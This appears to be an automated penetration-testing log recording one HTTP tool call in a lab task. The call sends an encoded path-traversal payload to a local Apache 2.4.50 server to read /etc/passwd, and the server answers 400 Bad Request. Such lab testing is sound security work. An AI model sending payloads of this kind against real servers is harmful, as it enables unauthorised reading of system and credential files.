# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Call ID**: 3ETZBkYUW9gwokXaJoRTZw312NU

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
method: GET
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32835/icons/.%2e/%2e%2e/etc/passwd
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32835/icons/.%2e/%2e%2e/etc/passwd)
[info] request packet (198 bytes):
GET /icons/.%2e/%2e%2e/etc/passwd HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32835 is open
[info] dns: 969ns, connect: 401.053µs, server: 734.462µs, total: 2.142985ms
[info] response: HTTP/1.1 400 Bad Request (body size: 226)
[info] request packet [size:198] saved to /home/djx/yakit-projects/temp/http-request-852535799.txt
[info] response packet [size:406] saved to /home/djx/yakit-projects/temp/http-response-1960219260.txt
[info] response packet (406 bytes):
HTTP/1.1 400 Bad Request
Date: Sun, 31 May 2026 05:13:06 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 226

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
</body></html>

``````````

## STDERR

(empty)
